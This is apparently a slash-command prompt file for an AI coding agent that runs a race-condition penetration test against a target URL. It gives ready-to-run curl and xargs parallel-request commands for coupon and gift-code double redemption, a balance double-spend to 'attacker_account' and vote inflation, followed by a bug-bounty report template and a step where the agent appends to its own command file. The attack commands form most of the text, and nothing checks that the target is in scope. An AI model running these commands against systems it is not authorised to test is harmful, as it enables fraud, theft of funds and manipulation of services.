# Race Condition — Race Condition / Time-of-Check Time-of-Use

Target: $ARGUMENTS

Execute a full race condition assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "race-condition"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find operations that are sensitive to timing and should only execute once:
- Coupon/promo code redemption (one-time use codes)
- Gift card / voucher redemption
- Account credit / reward point redemption
- Vote / like / reaction (once per user)
- Password reset token (single use)
- Invitation link (single use)
- Free trial activation (once per account)
- Two-factor authentication bypass attempt
- Transaction / payment processing
- Inventory reservation / booking

---

## Phase 3 — Attack

### Attack Method — Parallel Request Flooding
Send many identical requests simultaneously using curl's parallel mode or xargs:

```bash
# Method 1: curl parallel (curl 7.68+)
# Replace with actual endpoint and parameters:
seq 20 | xargs -P 20 -I {} curl -s -X POST https://target.com/api/redeem \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"coupon_code":"SAVE50"}' \
  -o /tmp/race_{}.txt

# Check responses:
grep -h "" /tmp/race_*.txt | sort | uniq -c
```

```bash
# Method 2: background jobs
for i in $(seq 1 15); do
  curl -s -X POST https://target.com/api/redeem \
    -H "Authorization: Bearer TOKEN" \
    -d '{"code":"GIFT123"}' &
done
wait
```

```bash
# Method 3: curl --parallel flag
for i in $(seq 1 10); do
  echo "url = https://target.com/api/vote"
  echo "-X POST"
  echo '-H "Authorization: Bearer TOKEN"'
  echo '-d "{\"item_id\":\"123\"}"'
done | curl -s --parallel --config -
```

### Specific Race Condition Tests

**Coupon Double Redemption:**
```bash
seq 10 | xargs -P 10 -I {} curl -s -X POST https://target.com/api/coupon/redeem \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"TESTCODE10"}' > /tmp/race_out.txt 2>&1
cat /tmp/race_out.txt | grep -o '"success":true' | wc -l
# If count > 1 = race condition confirmed
```

**Balance Double-Spend:**
```bash
seq 10 | xargs -P 10 -I {} curl -s -X POST https://target.com/api/transfer \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"amount": 100, "to": "attacker_account"}' > /tmp/transfer.txt
grep -c '"status":"success"' /tmp/transfer.txt
```

**Like/Vote Multiple Times:**
```bash
seq 20 | xargs -P 20 -I {} curl -s -X POST https://target.com/api/like \
  -H "Authorization: Bearer TOKEN" \
  -d '{"post_id":"123"}' -o /tmp/like_{}.txt
```

---

## Phase 4 — Confirm

Confirmed if:
- Multiple "success" responses for a single-use operation
- Balance/credits decremented multiple times (double-spend)
- Multiple coupon/voucher redemptions from one code
- Vote count inflated beyond expected

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Race Conditions on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Race Condition — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which operation, number of parallel requests sent, how many succeeded}

## Vulnerable Endpoint
{URL + method}

## Proof of Concept

### Parallel Request Command
```bash
{exact command that triggered the race condition}
```

### Raw HTTP Request (single instance)
```
{full request}
```

### Response Evidence
```
{show multiple success responses — e.g., "Received 7 success responses for a single-use coupon"}
```

## Impact
{Concrete — "Attacker can redeem a single-use $50 coupon code 7+ times in parallel, resulting in $350 of unauthorized discounts"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Use database-level atomic operations / transactions. Implement optimistic locking. Use idempotency keys. Apply mutex locks for single-use operations.
```

---

## Phase 6 — Self-Update

Append new confirmed race condition scenarios to C:\Users\Harikrishna_Valugond\.claude\commands\race-condition.md.
